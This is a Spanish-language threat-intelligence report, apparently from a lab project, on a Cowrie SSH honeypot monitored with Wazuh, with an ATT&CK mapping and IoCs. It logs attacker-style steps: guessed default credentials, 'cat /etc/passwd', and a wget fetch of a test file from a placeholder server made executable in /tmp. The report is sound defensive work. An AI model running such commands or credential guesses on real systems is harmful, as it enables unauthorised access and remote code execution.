# Entregable 4: Perfil del Atacante e Inteligencia de Amenazas (CTI)

## 1. Resumen Ejecutivo de Inteligencia
Durante las pruebas controladas de validación contra la superficie expuesta del Hotel Casa Bahía (`VIP-Ubuntu-Cowrie`, puerto `TCP/2222`), el honeypot **Cowrie** capturó sesiones automatizadas de fuerza bruta SSH seguidas de reconocimiento básico del sistema y descarga de un artefacto de prueba (`eicar.com`). La correlación en **Wazuh** permitió enriquecer los indicadores de compromiso (IoC) y bloquear el origen antes de que pudiera intentar pivoteo hacia la red interna.

## 2. Credenciales Probadas (Vector de Acceso Inicial)
- **Usuarios más frecuentes:** `root`, `admin`, `usuario`, `ubuntu`, `test`, `hoteladmin`
- **Contraseñas probadas:** `123456`, `admin`, `password`, `root`, `12345678`, `hotel2026`
- **Reglas disparadas en Wazuh:** `100101` (intento de login fallido en Cowrie) y `100102` (acceso exitoso al señuelo SSH).

## 3. Comandos Ejecutados en Sesión Interactiva
Una vez concedido el acceso simulado en el entorno trampa de Cowrie, se registraron los siguientes comandos (`cowrie.eventid: cowrie.command.input`):
- `uname -a`
- `whoami`
- `id`
- `cat /etc/passwd`
- `wget http://<servidor-pruebas>/eicar.com -O /tmp/eicar.com`
- `chmod +x /tmp/eicar.com`

## 4. Artefactos Capturados y Enriquecimiento CTI
- **Muestra analizada:** `eicar.com` (archivo estándar de prueba antimalware)
- **Hash SHA-256:** `275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f`
- **Enriquecimiento con VirusTotal (`wazuh-integratord`):** Consulta automática del hash mediante API REST generando alerta de detección positiva en Wazuh (`rule.id: 87105`).
- **Enriquecimiento de IP de origen (`ioc-atacantes`):** Como las máquinas de prueba usan direccionamiento privado RFC 1918 (donde las fuentes externas no reportan reputación pública), se implementó la lista CDB `/var/ossec/etc/lists/ioc-atacantes` (incluyendo `185.220.101.1` y la IP atacante controlada) disparando la regla `100104` (nivel 13).

## 5. Mapeo Táctico MITRE ATT&CK
| Táctica | Técnica MITRE ATT&CK | ID | Evidencia observada en Cowrie / Wazuh |
| :--- | :--- | :---: | :--- |
| **Credential Access** | Brute Force: Password Guessing | `T1110.001` | Múltiples fallos `cowrie.login.failed` desde la misma IP WAN (Regla `100101`) |
| **Initial Access** | Valid Accounts | `T1078` | Apertura de sesión SSH trampa `cowrie.login.success` (Regla `100102`) |
| **Execution** | Command and Scripting Interpreter: Unix Shell | `T1059.004` | Ejecución de comandos de enumeración en shell simulada (Regla `100103`) |
| **Discovery** | System Information Discovery | `T1082` | Ejecución de `uname -a`, `id` y lectura de `/etc/passwd` |
| **Command and Control** | Ingress Tool Transfer | `T1105` | Descarga de artefacto vía `wget` y detección SHA-256 en VirusTotal |
